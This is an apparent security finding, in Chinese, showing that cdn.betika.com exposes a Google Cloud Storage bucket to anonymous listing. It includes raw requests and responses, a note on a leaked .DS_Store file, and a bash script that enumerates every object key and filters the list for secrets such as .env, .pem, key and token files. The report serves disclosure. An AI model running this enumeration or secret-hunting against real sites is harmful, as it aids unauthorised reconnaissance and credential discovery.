# cdn.betika.com → GCS 桶 betika-cdn：匿名 ListBucket

## 结论
`https://cdn.betika.com/` 不是 SPA/静态首页，而是直接挂着 Google Cloud Storage 桶 **betika-cdn** 的
XML API 列表接口。匿名（零 Cookie / 零 Authorization）GET 根路径即返回 `<ListBucketResult>`，
支持 `prefix` / `marker` / `max-keys`，`IsTruncated` 分页可枚举整个桶。

## 原始请求 / 响应
### 1) 根路径（一发定性）
```
GET / HTTP/2
Host: cdn.betika.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
```
```
HTTP/2 200
content-type: application/xml
access-control-allow-origin: *
cf-cache-status: HIT

<?xml version='1.0' encoding='UTF-8'?><ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
<Name>betika-cdn</Name><Prefix></Prefix><Marker></Marker>
<NextMarker>int_assets/crash-games/FOOTBALL-x/1000x1334.jpg</NextMarker>
<MaxKeys>1000</MaxKeys><IsTruncated>true</IsTruncated>
<Contents><Key>...</Key><Generation>...</Generation><MetaGeneration>...</MetaGeneration>...
```
`Generation` / `MetaGeneration` 是 GCS XML API 特有的对象版本字段（AWS S3 没有），据此确认后端是
Google Cloud Storage，而不是 S3 兼容层或 MinIO。

### 2) 单页取样（max-keys=2）
```
GET /?max-keys=2 HTTP/2
Host: cdn.betika.com
```
```
HTTP/2 200
<?xml version='1.0' encoding='UTF-8'?><ListBucketResult xmlns='http://doc.s3.amazonaws.com/2006-03-01'>
<Name>betika-cdn</Name><Prefix></Prefix><Marker></Marker>
<NextMarker>GA4/ga4-analytics-event-config.json</NextMarker>
<MaxKeys>2</MaxKeys><IsTruncated>true</IsTruncated>
<Contents><Key>GA4/et/ga4-analytics-event-config.json</Key><Generation>1713103036928348</Generation>...
```
`MaxKeys=2` 生效 + `NextMarker` 有效 → 查询参数与分页均可用。

### 3) 一页 1000 条的首段目录分布
```
int_assets/            512
country-flags/         320
betika-web-landing/     92
int_assests/            58
GA4/                    *.json（ga4-analytics-event-config.json 等）
betika-web-landing/.DS_Store   1
```
`int_assets/` 与 `int_assests/` 是两个不同的真实目录（拼写不同），别合并。

### 4) 非业务产物（目录/文件清单泄露）
```
GET /betika-web-landing/.DS_Store HTTP/2
Host: cdn.betika.com
```
对象存在（在清单中 `<Key>betika-web-landing/.DS_Store</Key>`）；`.DS_Store` 内含同级目录/文件名，
是继续猜路径的现成字典。

## 复现脚本（全量枚举 + 高价值筛选）
```bash
BASE='https://cdn.betika.com'
M=""; : > all_keys.txt
while :; do
  curl -sk --noproxy '*' -G "$BASE/" --data-urlencode 'max-keys=1000' \
       ${M:+--data-urlencode "marker=$M"} -o p.xml
  grep -o '<Key>[^<]*</Key>' p.xml | sed 's/<[^>]*>//g' >> all_keys.txt
  M=$(grep -o '<NextMarker>[^<]*' p.xml | sed 's/<NextMarker>//')
  grep -q '<IsTruncated>true' p.xml || break
  [ -z "$M" ] && break
  sleep 1
done
sort -u all_keys.txt | wc -l
grep -Ei '\.ds_store$|\.env|config.*\.json$|\.map$|\.sql$|\.bak$|\.zip$|\.tar|\.pem$|\.key$|secret|credential|token' all_keys.txt
```

## 判据
- 200 + `content-type: application/xml` + `<ListBucketResult>` 且 `<Name>` 为桶名 → 匿名 ListBucket 成立。
- 随机路径应回 404/NoSuchKey（阴性对照），排除 catch-all。
- 命中 `AccessDenied` → list 未开放，转「已知 Key 直读」。

## 影响面
只读、低危：暴露营销/内部资源目录结构、GA4 埋点配置文件名、`.DS_Store` 等发布残留；
本身不含凭据，但对象键清单是后续定向探测（备份、配置、source map、私钥）的入口型资产测绘数据。